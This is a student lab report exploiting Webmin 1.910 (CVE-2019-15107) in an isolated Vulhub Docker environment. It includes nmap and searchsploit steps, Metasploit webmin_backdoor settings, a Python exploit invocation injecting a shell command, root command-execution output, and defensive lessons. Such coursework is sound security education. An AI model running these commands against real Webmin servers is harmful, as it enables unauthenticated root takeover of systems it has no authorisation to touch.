# Orion Mission - Laboratory 9: Offensive Security Report
**Author:** Tadeusz Leszczyński  
**Course:** Cybersecurity and Systems Engineering for Orbital and Space Observation Systems  
**University:** AGH University of Krakow  

---

## 1. Selected Target Description
The target selected for this independent exploitation exercise is **Webmin version 1.910**, deployed via the Vulhub framework. Webmin is a web-based system administration interface for Unix-like systems. In a production orbital system environment, leaving such a service exposed poses a critical risk to the command-and-control infrastructure.

## 2. Deployment Instructions
The vulnerable service was deployed locally using Docker Compose in an isolated network environment.

```bash
# Navigate to the scenario directory
cd vulhub/webmin/CVE-2019-15107

# Deploy the container environment
docker compose up -d

3. Service Identification Results (Reconnaissance)
An active port scan was performed using Nmap to identify open ports and service versions.

nmap -sV localhost -p 10000
Output:

Port: 10000/tcp

State: open

Service: http

Version: MiniServ 1.910 (Webmin httpd)

(Screenshot reference: screenshots/1_service_discovery.png)

4. Vulnerability Information & Exploit Discovery
Identified CVE: CVE-2019-15107

Vulnerability Type: Command Injection leading to Remote Code Execution (RCE)

Vulnerable Endpoint: password_change.cgi via parameters old and expired.

Exploit Discovery Process:
Using the searchsploit utility on the host system, public exploit availability was verified:

searchsploit "webmin 1.910"
The search confirmed the existence of an automated Metasploit module (exploit/linux/http/webmin_backdoor).

(Screenshot reference: screenshots/2_vulnerability_identification.png)

5. Exploitation Methodology
Phase A: Automated Exploitation (Metasploit Framework)
Metasploit was launched inside a dedicated Docker container. The backdoor module was configured to match the internal container network (172.19.0.0/16).

Fragment kodu
use exploit/linux/http/webmin_backdoor
set RHOSTS 172.19.0.2
set RPORT 10000
set SSL true
set LHOST 172.19.0.3
set AutoCheck false
run
Phase B: Manual Exploitation (Custom Python Script)
To understand the underlying vulnerability, a standalone Python exploit was executed to manually deliver a payload via an HTTP POST request:

python3 manual_webmin_exploit.py https://localhost:10000 "uname -a > /tmp/orion_evidence.txt"
6. Evidence of Successful Exploitation
Proof of Command Execution (Manual Script)
The execution of the injected command was verified directly within the container filesystem, confirming that arbitrary commands are executed under the root security context:

docker exec -it cve-2019-15107-web-1 cat /tmp/orion_evidence.txt
Output:
Linux e6e96f5a61c2 6.17.0-29-generic #29~24.04.1-Ubuntu SMP PREEMPT_DYNAMIC Mon May 11 10:30:58 UTC 2 x86_64 GNU/Linux

(Screenshot reference: screenshots/4_command_execution.png)

Proof of Shell Access (Interactive Session)
An interactive reverse shell callback was successfully captured, providing complete remote administrative control over the target container:

(Screenshot reference: screenshots/3_exploit_execution.png & screenshots/5_interactive_shell.png)

7. Reflection and Lessons Learned
The Danger of Unauthenticated Endpoints: Vulnerabilities in administrative tools like Webmin are devastating because they allow full system takeover (root access) without requiring any valid credentials.

Defense in Depth: Perimeter firewalls must always block external access to management ports (like 10000). Defensive architectures should implement strict monitoring for spawned shell processes (like bash -i) originating from web application daemons (like miniserv.pl).

Automation vs. Manual Analysis: While tools like Metasploit drastically accelerate the exploitation phase, writing custom validation scripts (such as the Python proof-of-concept) is critical to understanding exactly how złośliwy input traverses application logic.
